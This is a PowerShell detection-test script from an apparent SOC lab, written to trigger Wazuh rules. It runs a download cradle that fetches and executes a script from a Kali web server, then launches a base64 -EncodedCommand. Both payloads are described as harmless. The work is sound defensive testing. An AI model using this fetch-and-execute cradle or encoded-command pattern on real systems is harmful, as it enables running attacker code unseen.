#Requires -RunAsAdministrator
<#
.SYNOPSIS
    Attack 3 - PowerShell download cradle (T1059.001 / T1105) and encoded command (T1027).
    Generates telemetry for detection rules R09 (100140) and R10 (100141).

.DESCRIPTION
    This is a DETECTION TEST, not malware. It downloads simulations/payloads/hello.ps1
    from the Kali web server - a harmless script that only writes a marker file - and
    also launches an encoded command that just prints a line. The value is the
    download-and-execute *pattern* and the -EncodedCommand flag, which is exactly
    what the rules look for in Script Block Logging (4104) and Sysmon process creation.

    Run 05-... with Cleanup is not needed - nothing persistent is created beyond the
    marker file under C:\SOCLab\out.

.EXAMPLE
    .\05-powershell-download.ps1 -KaliIp 10.10.10.40 -Run 1
#>
param(
    [Parameter(Mandatory)][string]$KaliIp,
    [int]$Run = 1,
    [int]$Port = 8000
)
$ErrorActionPreference = 'Continue'
$url = "http://${KaliIp}:${Port}/hello.ps1"
$startUtc = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
Write-Host "[*] Run $Run start (UTC): $startUtc" -ForegroundColor Cyan
Write-Host "    Record this in testing\attack-log.csv as test T03-run$Run (expected rules 100140;100141)"

# --- Part A: download cradle (benign payload) -> R09 -------------------------
Write-Host "`n[A] Download cradle fetching the harmless marker payload from $url" -ForegroundColor Yellow
try {
    Invoke-Expression (New-Object System.Net.WebClient).DownloadString($url)
} catch {
    Write-Warning "Download failed - is serve-payload.sh running on Kali? ($_)"
}

# --- Part B: encoded command (benign) -> R10 ---------------------------------
Write-Host "`n[B] Launching an encoded PowerShell command (harmless Write-Output)" -ForegroundColor Yellow
$inner  = "Write-Output '[lab] encoded command executed at $(Get-Date -Format o)'"
$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($inner))
powershell.exe -NoProfile -EncodedCommand $encoded

Write-Host "`n[+] Done. Check the Wazuh dashboard:" -ForegroundColor Green
Write-Host "    rule.id:100140  (download cradle, from PowerShell 4104)"
Write-Host "    rule.id:100141  (encoded command, from Sysmon 1)"
Write-Host "    On the endpoint: Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 3 | fl TimeCreated,Id"
